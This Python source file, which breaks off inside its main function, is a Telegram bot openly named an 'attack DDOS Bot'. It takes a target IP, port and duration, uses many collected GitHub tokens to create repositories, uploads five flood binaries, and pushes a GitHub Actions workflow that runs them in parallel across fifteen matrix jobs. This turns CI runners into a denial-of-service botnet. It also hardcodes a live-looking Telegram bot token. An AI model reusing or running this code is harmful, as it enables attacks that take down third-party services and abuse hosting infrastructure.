import os
import json
import logging
import threading
import time
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, ConversationHandler
from github import Github, GithubException
import requests

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Configuration
BOT_TOKEN = "7833338001:AAFbfDM6vhA_8k96V2ZyC3beOc0bwAkxZkM"
YML_FILE_PATH = ".github/workflows/main.yml"
BINARY_CONFIGS = {
    "vishal": {
        "command": "./vishal {ip} {port} {time}",
        "threads": None
    },
    "fuck": {
        "command": "./fuck {ip} {port} {time} {threads}",
        "threads": 1400
    },
    "flame": {
        "command": "./flame {ip} {port} {time}",
        "threads": None
    },
    "soul": {
        "command": "./soul {ip} {port} {time} {threads}",
        "threads": 999
    },
    "soulcracks": {
        "command": "./soulcracks {ip} {port} {time} {threads}",
        "threads": 999
    }
}
ADMIN_ID = 1817896911

# Conversation states
UPLOADING_BINARIES = 1

# Global variables for attack management
current_attack = None
attack_lock = threading.Lock()
# REMOVED: cooldown_until = 0
# REMOVED: COOLDOWN_DURATION = 40  # 40 seconds cooldown after attack finishes

# Track uploaded binaries by repository
uploaded_binaries = {}  # Format: {username: [list_of_binary_names]}

# Load users from JSON file
def load_users():
    try:
        with open('users.json', 'r') as f:
            users_data = json.load(f)
            if not users_data:
                users_data = [ADMIN_ID]
                save_users(users_data)
            return set(users_data)
    except FileNotFoundError:
        initial_users = [ADMIN_ID]
        save_users(initial_users)
        return set(initial_users)

def save_users(users):
    with open('users.json', 'w') as f:
        json.dump(list(users), f)

# Load GitHub tokens from JSON file
def load_github_tokens():
    try:
        with open('github_tokens.json', 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        return []

def save_github_tokens(tokens):
    with open('github_tokens.json', 'w') as f:
        json.dump(tokens, f, indent=2)

# Load attack state
def load_attack_state():
    try:
        with open('attack_state.json', 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        return {"current_attack": None}  # REMOVED: "cooldown_until": 0

def save_attack_state():
    state = {
        "current_attack": current_attack,
        # REMOVED: "cooldown_until": cooldown_until
    }
    with open('attack_state.json', 'w') as f:
        json.dump(state, f, indent=2)

# Load uploaded binaries
def load_uploaded_binaries():
    try:
        with open('uploaded_binaries.json', 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        return {}

def save_uploaded_binaries():
    with open('uploaded_binaries.json', 'w') as f:
        json.dump(uploaded_binaries, f, indent=2)

# Initialize
authorized_users = load_users()
github_tokens = load_github_tokens()
uploaded_binaries = load_uploaded_binaries()

attack_state = load_attack_state()
current_attack = attack_state.get("current_attack")
# REMOVED: cooldown_until = attack_state.get("cooldown_until", 0)

def is_admin(user_id):
    return user_id == ADMIN_ID

def can_start_attack():
    """Check if new attack can be started"""
    global current_attack  # REMOVED: , cooldown_until
    
    if current_attack is not None:
        current_time = time.time()
        remaining = max(0, int(current_attack['estimated_end_time'] - current_time))
        return False, f"🚫 **Attack Already Running!**\n\nPlease wait for current attack to finish. Remaining time: {remaining} seconds."
    
    # REMOVED COOLDOWN CHECK
    return True, "Ready for new attack"

def start_attack(ip, port, time_val, user_id):
    """Start a new attack"""
    global current_attack
    current_attack = {
        "ip": ip,
        "port": port,
        "time": time_val,
        "user_id": user_id,
        "start_time": time.time(),
        "estimated_end_time": time.time() + int(time_val)
    }
    save_attack_state()

def finish_attack():
    """Finish current attack"""
    global current_attack  # REMOVED: , cooldown_until
    current_attack = None
    # REMOVED COOLDOWN: cooldown_until = time.time() + COOLDOWN_DURATION
    save_attack_state()

def stop_attack():
    """Stop current attack"""
    global current_attack  # REMOVED: , cooldown_until
    current_attack = None
    # REMOVED COOLDOWN: cooldown_until = time.time() + COOLDOWN_DURATION
    save_attack_state()

def get_attack_status():
    """Get current attack status"""
    global current_attack  # REMOVED: , cooldown_until
    
    if current_attack is not None:
        current_time = time.time()
        elapsed = int(current_time - current_attack['start_time'])
        remaining = max(0, int(current_attack['estimated_end_time'] - current_time))
        
        return {
            "status": "running",
            "attack": current_attack,
            "elapsed": elapsed,
            "remaining": remaining
        }
    
    # REMOVED COOLDOWN CHECK
    return {"status": "ready"}

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to use this bot.")
        return
    
    attack_status = get_attack_status()
    
    if attack_status["status"] == "running":
        attack = attack_status["attack"]
        await update.message.reply_text(
            f"🚫 **Attack Currently Running**\n\n"
            f"• 🎯 Target: `{attack['ip']}:{attack['port']}`\n"
            f"• ⏰ Time: `{attack['time']}`\n"
            f"• ⏱️ Elapsed: `{attack_status['elapsed']}s`\n"
            f"• 🕐 Remaining: `{attack_status['remaining']}s`\n\n"
            f"**Please wait for current attack to finish.**"
        )
        return
    
    # REMOVED COOLDOWN CHECK
    
    # Check if binaries are uploaded
    missing_binaries = []
    for binary_name in BINARY_CONFIGS.keys():
        available = any(binary_name in binaries for binaries in uploaded_binaries.values())
        if not available:
            missing_binaries.append(binary_name)
    
    binary_status = ""
    if missing_binaries:
        binary_status = f"❌ **Missing Binaries:** {', '.join(missing_binaries)}\nUse /binary_upload to upload missing binaries.\n"
    else:
        binary_status = "✅ **All 5 binaries ready:** vishal, fuck, flame, soul, soulcracks\n"
    
    welcome_message = f"""
🚀 **Welcome to attack DDOS Bot** 🚀

{binary_status}
Available Commands:
/attack <ip> <port> <time> - Start attack from all VPS servers (ALL 5 BINARIES SIMULTANEOUSLY)
/stop - Stop all attacks instantly
/status - Check current attack status
/add <user_id> - Add authorized user (Admin only)
/remove <user_id> - Remove authorized user (Admin only)
/users - List authorized users
/stats - Bot statistics (Admin only)
/addtoken <token1> <token2> ... - Add multiple GitHub tokens (up to 50 at once)
/tokens - List all GitHub tokens
/removetoken <number> - Remove GitHub token
/binary_upload - Upload 5 binaries to all repositories

**Attack Features:**
• 🚀 **5 Binaries Simultaneously:** vishal, fuck, flame, soul, soulcracks
• ⚡ **Parallel Execution:** All binaries run at EXACT SAME TIME
• 🔧 **Optimized Threads:** 
  - fuck: 1400 threads
  - soul: 999 threads  
  - soulcracks: 999 threads

**Rules:**
• Only one attack can run at a time
    """  # REMOVED: • 40 seconds cooldown after attack finishes
    await update.message.reply_text(welcome_message)

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to use this bot.")
        return
    
    attack_status = get_attack_status()
    
    # Check binary availability
    binary_info = ""
    available_binaries = []
    for binary_name in BINARY_CONFIGS.keys():
        if any(binary_name in binaries for binaries in uploaded_binaries.values()):
            available_binaries.append(f"✅ {binary_name}")
        else:
            available_binaries.append(f"❌ {binary_name}")
    
    binary_info = "\n".join(available_binaries)
    
    if attack_status["status"] == "running":
        attack = attack_status["attack"]
        message = (
            f"🔥 **Attack Currently Running**\n\n"
            f"• 🎯 Target: `{attack['ip']}:{attack['port']}`\n"
            f"• ⏰ Duration: `{attack['time']}s`\n"
            f"• ⏱️ Elapsed: `{attack_status['elapsed']}s`\n"
            f"• 🕐 Remaining: `{attack_status['remaining']}s`\n"
            f"• 👤 Started by: `{attack['user_id']}`\n\n"
            f"**Binaries Running:**\n{binary_info}\n\n"
            f"**Status:** ⚡ Running ALL 5 binaries simultaneously on all VPS"
        )
    
    # REMOVED COOLDOWN SECTION
    else:
        message = f"✅ **Ready for New Attack**\n\n**Available Binaries:**\n{binary_info}\n\nNo attack running. You can start new attack using /attack command."
    
    await update.message.reply_text(message)

async def attack_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to use this bot.")
        return
    
    can_start, message = can_start_attack()
    if not can_start:
        await update.message.reply_text(message)
        return
    
    if len(context.args) != 3:
        await update.message.reply_text("❌ Usage: /attack <ip> <port> <time>")
        return
    
    if not github_tokens:
        await update.message.reply_text("❌ No VPS servers added. Admin needs to add using /addtoken")
        return
    
    # Check if all binaries are uploaded
    missing_binaries = []
    for binary_name in BINARY_CONFIGS.keys():
        if not any(binary_name in binaries for binaries in uploaded_binaries.values()):
            missing_binaries.append(binary_name)
    
    if missing_binaries:
        await update.message.reply_text(
            f"❌ **Missing Binaries:** {', '.join(missing_binaries)}\n\n"
            f"Please upload all 5 binaries using /binary_upload command first."
        )
        return
    
    ip, port, time_val = context.args
    
    try:
        attack_duration = int(time_val)
        if attack_duration <= 0:
            await update.message.reply_text("❌ Time must be positive number")
            return
    except ValueError:
        await update.message.reply_text("❌ Time must be a number")
        return
    
    start_attack(ip, port, time_val, user_id)
    
    progress_msg = await update.message.reply_text("🚀 Starting attack with ALL 5 BINARIES simultaneously...")
    
    success_count = 0
    fail_count = 0
    
    threads = []
    results = []
    
    def update_single_token(token_data):
        try:
            result = update_yml_file(
                token_data['token'], 
                token_data['repo'], 
                ip, port, time_val
            )
            results.append((token_data['username'], result))
        except Exception as e:
            results.append((token_data['username'], False))
    
    for token_data in github_tokens:
        thread = threading.Thread(target=update_single_token, args=(token_data,))
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join()
    
    for username, success in results:
        if success:
            success_count += 1
        else:
            fail_count += 1
    
    message = f"""
✅ **Attack Started Successfully!**

🎯 **Attack Details:**
• 🖥️ Target IP: `{ip}`
• 🚪 Port: `{port}`
• ⏰ Duration: `{time_val}s`
• 🛡️ Method: **5-BINARY SIMULTANEOUS ATTACK**

⚡ **Binaries Running (ALL AT SAME TIME):**
• ✅ vishal - Basic flood
• ✅ fuck - 1400 threads optimized
• ✅ flame - Advanced flood  
• ✅ soul - 999 threads optimized
• ✅ soulcracks - 999 threads optimized

📈 **VPS Servers:**
• ✅ Successful: {success_count}
• ❌ Failed: {fail_count}
• 📊 Total: {len(github_tokens)}

**Status:** Running ALL 5 binaries on {success_count} VPS servers
    """  # REMOVED COOLDOWN INFO
    
    await progress_msg.edit_text(message)
    
    def monitor_attack_completion():
        time.sleep(attack_duration)
        finish_attack()
        logger.info(f"Attack completed automatically after {attack_duration} seconds")
    
    monitor_thread = threading.Thread(target=monitor_attack_completion)
    monitor_thread.daemon = True
    monitor_thread.start()
    
    if user_id != ADMIN_ID:
        admin_msg = f"👤 User {user_id} started attack:\nIP: {ip}, Port: {port}, Time: {time_val}\nServers: {success_count}/{len(github_tokens)} successful\nBinaries: ALL 5 running simultaneously"
        await context.bot.send_message(chat_id=ADMIN_ID, text=admin_msg)

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to use this bot.")
        return
    
    attack_status = get_attack_status()
    
    if attack_status["status"] != "running":
        await update.message.reply_text("❌ No attack is currently running.")
        return
    
    if not github_tokens:
        await update.message.reply_text("❌ No VPS servers added.")
        return
    
    progress_msg = await update.message.reply_text("🛑 INSTANTLY STOPPING ALL ATTACKS...")
    
    total_stopped = 0
    success_count = 0
    
    threads = []
    results = []
    
    def stop_single_token(token_data):
        try:
            stopped = instant_stop_all_jobs(
                token_data['token'], 
                token_data['repo']
            )
            results.append((token_data['username'], stopped))
        except Exception as e:
            results.append((token_data['username'], 0))
    
    for token_data in github_tokens:
        thread = threading.Thread(target=stop_single_token, args=(token_data,))
        threads.append(thread)
        thread.start()
    
    for thread in threads:
        thread.join()
    
    for username, stopped in results:
        total_stopped += stopped
        if stopped > 0:
            success_count += 1
    
    stop_attack()
    
    message = f"""
🛑 **ATTACK STOPPED SUCCESSFULLY!**

⚡ **Stop Results:**
• ✅ Jobs Cancelled: {total_stopped}
• ✅ Servers Processed: {success_count}/{len(github_tokens)}

**Status:** All attacks terminated (ALL 5 binaries stopped)
    """  # REMOVED COOLDOWN MESSAGE
    
    await progress_msg.edit_text(message)
    
    if user_id != ADMIN_ID:
        admin_msg = f"👤 User {user_id} stopped attack\nJobs Cancelled: {total_stopped}\nServers: {success_count}/{len(github_tokens)}"
        await context.bot.send_message(chat_id=ADMIN_ID, text=admin_msg)

def create_repository(token, repo_name="attack-ddos-bot"):
    """Create repository automatically if it doesn't exist"""
    try:
        g = Github(token)
        user = g.get_user()
        
        try:
            repo = user.get_repo(repo_name)
            return repo, False
        except GithubException:
            repo = user.create_repo(
                repo_name,
                description="attack DDOS Bot Repository",
                private=False,
                auto_init=False
            )
            return repo, True
    except Exception as e:
        raise Exception(f"Failed to create repository: {e}")

def update_yml_file(token, repo_name, ip, port, time_val):
    """Update the YML file on GitHub with new parameters - ALL BINARIES RUN SIMULTANEOUSLY"""
    
    # Create commands for all binaries - ALL RUN AT SAME TIME
    yml_content = f"""name: Multi-Binary Attack
on: [push]

jobs:
  multi_attack:
    runs-on: ubuntu-22.04
    strategy:
      matrix:
        n: [1,2,3,4,5,6,7,8,9,10,
            11,12,13,14,15]
    steps:
    - uses: actions/checkout@v3
    - run: chmod +x vishal fuck flame soul soulcracks
    
    # ALL BINARIES RUN SIMULTANEOUSLY - NO QUEUE
    - name: Run ALL 5 Binaries Simultaneously
      run: |
        # Start vishal in background
        sudo ./vishal {ip} {port} {time_val} &
        VISHAL_PID=$!
        
        # Start fuck with 1400 threads in background
        sudo ./fuck {ip} {port} {time_val} 1400 &
        FUCK_PID=$!
        
        # Start flame in background
        sudo ./flame {ip} {port} {time_val} &
        FLAME_PID=$!
        
        # Start soul with 999 threads in background
        sudo ./soul {ip} {port} {time_val} 999 &
        SOUL_PID=$!
        
        # Start soulcracks with 999 threads in background
        sudo ./soulcracks {ip} {port} {time_val} 999 &
        SOULCRACKS_PID=$!
        
        # Wait for all processes to complete
        wait $VISHAL_PID $FUCK_PID $FLAME_PID $SOUL_PID $SOULCRACKS_PID
"""
    
    try:
        g = Github(token)
        repo = g.get_repo(repo_name)
        
        try:
            file_content = repo.get_contents(YML_FILE_PATH)
            repo.update_file(
                YML_FILE_PATH,
                f"Update attack parameters - {ip}:{port}",
                yml_content,
                file_content.sha
            )
            logger.info(f"✅ Updated configuration for {repo_name}")
        except:
            repo.create_file(
                YML_FILE_PATH,
                f"Create attack parameters - {ip}:{port}",
                yml_content
            )
            logger.info(f"✅ Created configuration for {repo_name}")
        
        return True
    except Exception as e:
        logger.error(f"❌ Error for {repo_name}: {e}")
        return False

def instant_stop_all_jobs(token, repo_name):
    """Instantly stop all running jobs for a repository"""
    try:
        g = Github(token)
        repo = g.get_repo(repo_name)
        
        running_statuses = ['queued', 'in_progress', 'pending']
        total_cancelled = 0
        
        for status in running_statuses:
            try:
                workflows = repo.get_workflow_runs(status=status)
                for workflow in workflows:
                    try:
                        workflow.cancel()
                        total_cancelled += 1
                        logger.info(f"✅ INSTANT STOP: Cancelled {status} workflow {workflow.id} for {repo_name}")
                    except Exception as e:
                        logger.error(f"❌ Error cancelling workflow {workflow.id}: {e}")
            except Exception as e:
                logger.error(f"❌ Error getting {status} workflows: {e}")
        
        return total_cancelled
        
    except Exception as e:
        logger.error(f"❌ Error accessing {repo_name}: {e}")
        return 0

async def addtoken_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can add VPS servers.")
        return
    
    if not context.args:
        await update.message.reply_text("❌ Usage: /addtoken <token1> <token2> <token3> ... (up to 50 tokens at once)")
        return
    
    # Check if too many tokens are provided
    if len(context.args) > 50:
        await update.message.reply_text("❌ Maximum 50 tokens can be added at once. Please provide fewer tokens.")
        return
    
    repo_name = "attack-ddos-bot"
    progress_msg = await update.message.reply_text(f"🔄 Adding {len(context.args)} tokens...")
    
    added_tokens = []
    existing_tokens = []
    failed_tokens = []
    
    # Process tokens in parallel for better performance
    results = []
    
    def process_single_token(token):
        try:
            # Check if token already exists
            for existing_token in github_tokens:
                if existing_token['token'] == token:
                    return token, "exists"
            
            # Validate token and create repository
            g = Github(token)
            user = g.get_user()
            username = user.login
            
            repo, created = create_repository(token, repo_name)
            
            # Add to results
            return {
                'token': token,
                'username': username,
                'repo': f"{username}/{repo_name}",
                'created': created,
                'status': 'success'
            }
        except Exception as e:
            return {
                'token': token,
                'error': str(e),
                'status': 'failed'
            }
    
    # Process tokens
    for token in context.args:
        result = process_single_token(token)
        if isinstance(result, tuple):  # Token already exists
            existing_tokens.append(token)
        elif result['status'] == 'success':
            results.append(result)
        else:
            failed_tokens.append((token, result['error']))
    
    # Add successful tokens to github_tokens list
    for result in results:
        new_token_data = {
            'token': result['token'],
            'username': result['username'],
            'repo': result['repo']
        }
        github_tokens.append(new_token_data)
        
        # Initialize empty binary list for this user
        if result['username'] not in uploaded_binaries:
            uploaded_binaries[result['username']] = []
        
        added_tokens.append(f"`{result['username']}`")
    
    # Save updated tokens list
    save_github_tokens(github_tokens)
    save_uploaded_binaries()
    
    # Build result message
    message_parts = []
    
    if added_tokens:
        message_parts.append(f"✅ **Added {len(added_tokens)} New Token(s):**\n" + "\n".join([f"• {token}" for token in added_tokens]))
    
    if existing_tokens:
        message_parts.append(f"⚠️ **Skipped {len(existing_tokens)} Existing Token(s)**")
    
    if failed_tokens:
        message_parts.append(f"❌ **Failed to add {len(failed_tokens)} Token(s):**")
        for token, error in failed_tokens:
            message_parts.append(f"• `{token[:10]}...`: {error}")
    
    message_parts.append(f"\n📊 **Total VPS Servers:** {len(github_tokens)}")
    
    result_message = "\n\n".join(message_parts)
    
    # Send final message (split if too long)
    if len(result_message) > 4000:
        # Split into multiple messages
        await progress_msg.edit_text(result_message[:4000])
        remaining = result_message[4000:]
        while remaining:
            await update.message.reply_text(remaining[:4000])
            remaining = remaining[4000:]
    else:
        await progress_msg.edit_text(result_message)

async def tokens_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can view VPS servers.")
        return
    
    if not github_tokens:
        await update.message.reply_text("❌ No VPS servers added yet.")
        return
    
    tokens_list = "🔧 **VPS Servers:**\n\n"
    for i, token_data in enumerate(github_tokens, 1):
        binaries_uploaded = len(uploaded_binaries.get(token_data['username'], []))
        tokens_list += f"{i}. 🖥️ `{token_data['username']}`\n   🌐 `{token_data['repo']}`\n   📦 Binaries: {binaries_uploaded}/5 uploaded\n\n"
    
    tokens_list += f"📊 **Total Servers:** {len(github_tokens)}"
    await update.message.reply_text(tokens_list)

async def removetoken_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can remove VPS servers.")
        return
    
    if len(context.args) != 1:
        await update.message.reply_text("❌ Usage: /removetoken <number>")
        return
    
    try:
        token_num = int(context.args[0])
        if token_num < 1 or token_num > len(github_tokens):
            await update.message.reply_text(f"❌ Invalid number. Use number between 1-{len(github_tokens)}")
            return
        
        removed_token = github_tokens.pop(token_num - 1)
        save_github_tokens(github_tokens)
        
        # Remove from uploaded binaries tracking
        if removed_token['username'] in uploaded_binaries:
            del uploaded_binaries[removed_token['username']]
            save_uploaded_binaries()
        
        await update.message.reply_text(
            f"✅ VPS Server Removed!\n\n"
            f"🖥️ Server ID: `{removed_token['username']}`\n"
            f"🌐 Location: `{removed_token['repo']}`\n"
            f"📊 Remaining Servers: {len(github_tokens)}"
        )
        
    except ValueError:
        await update.message.reply_text("❌ Invalid number.")

# Binary Upload Conversation - UPLOAD ALL 5 BINARIES
async def binary_upload_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can upload binary files.")
        return ConversationHandler.END
    
    if not github_tokens:
        await update.message.reply_text("❌ No VPS servers added. Use /addtoken first.")
        return ConversationHandler.END
    
    # Reset binary list in context
    context.user_data['uploaded_files'] = {}
    
    # List required binaries
    required_binaries = "\n".join([f"• `{binary}`" for binary in BINARY_CONFIGS.keys()])
    
    await update.message.reply_text(
        f"📤 **Upload 5 Binary Files**\n\n"
        f"**Required Binaries:**\n{required_binaries}\n\n"
        f"**Upload Process:**\n"
        f"1. Send the **first binary file** (e.g., vishal)\n"
        f"2. I'll ask for the next one\n"
        f"3. Continue until all 5 are uploaded\n\n"
        f"**Please send the FIRST binary file now...**"
    )
    
    return UPLOADING_BINARIES

async def handle_binary_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can upload binary files.")
        return ConversationHandler.END
    
    if not update.message.document:
        await update.message.reply_text("❌ Please send a file, not text.")
        return UPLOADING_BINARIES
    
    # Get uploaded files from context
    uploaded_files = context.user_data.get('uploaded_files', {})
    
    # Get file details
    file_name = update.message.document.file_name
    file_size = update.message.document.file_size
    
    # Store file info temporarily
    uploaded_files[file_name] = {
        'file_id': update.message.document.file_id,
        'file_size': file_size
    }
    context.user_data['uploaded_files'] = uploaded_files
    
    # Check how many files uploaded
    uploaded_count = len(uploaded_files)
    
    if uploaded_count < len(BINARY_CONFIGS):
        # Still need more files
        remaining = len(BINARY_CONFIGS) - uploaded_count
        next_file = list(BINARY_CONFIGS.keys())[uploaded_count]
        
        await update.message.reply_text(
            f"✅ **File Received:** `{file_name}` ({file_size} bytes)\n\n"
            f"📊 Progress: {uploaded_count}/5 files\n"
            f"📦 Remaining: {remaining} files\n\n"
            f"**Please send the NEXT binary file:** `{next_file}`"
        )
        return UPLOADING_BINARIES
    else:
        # All 5 files received, start uploading to all repositories
        await update.message.reply_text(
            f"✅ **All 5 Files Received!**\n\n"
            f"📊 Files: {len(uploaded_files)}/5\n"
            f"📦 Total Size: {sum(f['file_size'] for f in uploaded_files.values())} bytes\n\n"
            f"📤 **Now uploading to ALL GitHub repositories...**"
        )
        
        # Download all files first
        temp_files = {}
        for file_name, file_info in uploaded_files.items():
            try:
                file = await context.bot.get_file(file_info['file_id'])
                file_path = f"temp_{file_name}_{user_id}"
                await file.download_to_drive(file_path)
                
                # Read binary content
                with open(file_path, 'rb') as f:
                    binary_content = f.read()
                
                temp_files[file_name] = binary_content
                os.remove(file_path)
                
            except Exception as e:
                await update.message.reply_text(f"❌ Error downloading {file_name}: {str(e)}")
                return ConversationHandler.END
        
        # Upload to all repositories
        progress_msg = await update.message.reply_text(f"📤 Uploading {len(temp_files)} binaries to {len(github_tokens)} repositories...")
        
        success_count = 0
        fail_count = 0
        repo_results = []
        
        def upload_to_repo(token_data):
            try:
                g = Github(token_data['token'])
                repo = g.get_repo(token_data['repo'])
                
                uploaded_count = 0
                
                for file_name, binary_content in temp_files.items():
                    try:
                        # Try to update existing file
                        existing_file = repo.get_contents(file_name)
                        repo.update_file(
                            file_name,
                            f"Update {file_name} binary",
                            binary_content,
                            existing_file.sha,
                            branch="main"
                        )
                        uploaded_count += 1
                    except:
                        # Create new file
                        repo.create_file(
                            file_name,
                            f"Upload {file_name} binary", 
                            binary_content,
                            branch="main"
                        )
                        uploaded_count += 1
                
                # Update uploaded binaries tracking
                if token_data['username'] not in uploaded_binaries:
                    uploaded_binaries[token_data['username']] = []
                
                for file_name in temp_files.keys():
                    if file_name not in uploaded_binaries[token_data['username']]:
                        uploaded_binaries[token_data['username']].append(file_name)
                
                repo_results.append((token_data['username'], True, uploaded_count))
                
            except Exception as e:
                repo_results.append((token_data['username'], False, str(e)))
        
        # Upload to all repositories in parallel
        threads = []
        for token_data in github_tokens:
            thread = threading.Thread(target=upload_to_repo, args=(token_data,))
            threads.append(thread)
            thread.start()
        
        for thread in threads:
            thread.join()
        
        for username, success, status in repo_results:
            if success:
                success_count += 1
            else:
                fail_count += 1
        
        # Save uploaded binaries tracking
        save_uploaded_binaries()
        
        # Create summary of uploaded binaries
        binary_list = "\n".join([f"• ✅ `{file_name}`" for file_name in temp_files.keys()])
        
        message = f"""
✅ **Binary Upload Completed!**

📊 **Upload Results:**
• ✅ Successful Repositories: {success_count}
• ❌ Failed Repositories: {fail_count}
• 📊 Total Repositories: {len(github_tokens)}

📦 **Binaries Uploaded:**
{binary_list}

⚡ **Attack Ready:** Now you can use /attack command to run ALL 5 binaries simultaneously!
        """
        
        await progress_msg.edit_text(message)
        return ConversationHandler.END

async def cancel_upload(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("❌ Binary upload cancelled.")
    return ConversationHandler.END

async def add_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can add users.")
        return
    
    if len(context.args) != 1:
        await update.message.reply_text("❌ Usage: /add <user_id>")
        return
    
    try:
        new_user_id = int(context.args[0])
        if new_user_id in authorized_users:
            await update.message.reply_text("❌ User already exists.")
            return
            
        authorized_users.add(new_user_id)
        save_users(authorized_users)
        await update.message.reply_text(f"✅ User `{new_user_id}` added successfully!")
        
        try:
            await context.bot.send_message(
                chat_id=new_user_id,
                text="🎉 You have been authorized to use attack DDOS Bot!\nUse /start to begin."
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")

async def remove_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can remove users.")
        return
    
    if len(context.args) != 1:
        await update.message.reply_text("❌ Usage: /remove <user_id>")
        return
    
    try:
        remove_user_id = int(context.args[0])
        if remove_user_id == ADMIN_ID:
            await update.message.reply_text("❌ Cannot remove admin user.")
            return
            
        if remove_user_id in authorized_users:
            authorized_users.remove(remove_user_id)
            save_users(authorized_users)
            await update.message.reply_text(f"✅ User `{remove_user_id}` removed successfully!")
        else:
            await update.message.reply_text("❌ User not found.")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")

async def list_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to view users.")
        return
    
    if not authorized_users:
        await update.message.reply_text("📝 No authorized users.")
        return
    
    users_list = []
    for uid in authorized_users:
        if uid == ADMIN_ID:
            users_list.append(f"• `{uid}` 👑 (Admin)")
        else:
            users_list.append(f"• `{uid}`")
    
    users_text = "\n".join(users_list)
    await update.message.reply_text(f"👥 **Authorized Users:**\n{users_text}")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if not is_admin(user_id):
        await update.message.reply_text("❌ Only admin can view statistics.")
        return
    
    attack_status = get_attack_status()
    
    status_info = ""
    if attack_status["status"] == "running":
        attack = attack_status["attack"]
        status_info = f"🔥 **Current Attack:**\nTarget: `{attack['ip']}:{attack['port']}`\nTime: `{attack['time']}s`\nRemaining: `{attack_status['remaining']}s`"
    # REMOVED COOLDOWN CHECK
    else:
        status_info = "✅ **Status:** Ready for new attack"
    
    # Calculate binary statistics
    binary_stats = []
    for binary_name in BINARY_CONFIGS.keys():
        available = sum(1 for binaries in uploaded_binaries.values() if binary_name in binaries)
        binary_stats.append(f"• `{binary_name}`: {available}/{len(github_tokens)} repositories")
    
    binary_info = "\n".join(binary_stats) if binary_stats else "❌ No binaries uploaded"
    
    stats_message = f"""
📊 **Bot Statistics**

👥 Total Users: {len(authorized_users)}
🔧 VPS Servers: {len(github_tokens)}
👑 Admin ID: `{ADMIN_ID}`

{status_info}

📦 **Binary Statistics:**
{binary_info}

**VPS Servers:**
"""
    
    for i, token_data in enumerate(github_tokens, 1):
        binaries_count = len(uploaded_binaries.get(token_data['username'], []))
        stats_message += f"{i}. `{token_data['username']}` - Binaries: {binaries_count}/5\n"
    
    await update.message.reply_text(stats_message)

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id not in authorized_users:
        await update.message.reply_text("❌ You are not authorized to use this bot.")
        return
    
    await update.message.reply_text("🤖 Use /attack command to start attack with ALL 5 BINARIES or /stop to instantly stop attacks.")

def main():
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add conversation handler for binary upload
    conv_handler = ConversationHandler(
        entry_points=[CommandHandler('binary_upload', binary_upload_command)],
        states={
            UPLOADING_BINARIES: [
                MessageHandler(filters.Document.ALL, handle_binary_file),
                CommandHandler('cancel', cancel_upload)
            ],
        },
        fallbacks=[CommandHandler('cancel', cancel_upload)]
    )
    
    # Add handlers
    application.add_handler(conv_handler)
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("attack", attack_command))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("addtoken", addtoken_command))
    application.add_handler(CommandHandler("tokens", tokens_command))
    application.add_handler(CommandHandler("removetoken", removetoken_command))
    application.add_handler(CommandHandler("add", add_user))
    application.add_handler(CommandHandler("remove", remove_user))
    application.add_handler(CommandHandler("users", list_users))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    print("🤖 Bot is running...")
    print(f"👑 Admin ID: {ADMIN_ID}")
    print(f"📝 Users: {len(authorized_users)}")
    print(f"🔧 VPS Servers: {len(github_tokens)}")
    
    # Print binary status
    print(f"📦 Binary Configuration: {len(BINARY_CONFIGS)} binaries")
    for binary_name, config in BINARY_CONFIGS.items():
        available = sum(1 for binaries in uploaded_binaries.values() if binary_name in binaries)
        print(f"  • {binary_name}: {available}/{len(github_tokens)} repositories")
    
    attack_status = get_attack_status()
    if attack_status["status"] == "running":
        attack = attack_status["attack"]
        print(f"🔥 Current Attack: {attack['ip']}:{attack['port']} for {attack['time']}s")
        print(f"⏱️ Remaining: {attack_status['remaining']}s")
    # REMOVED COOLDOWN PRINT
    else:
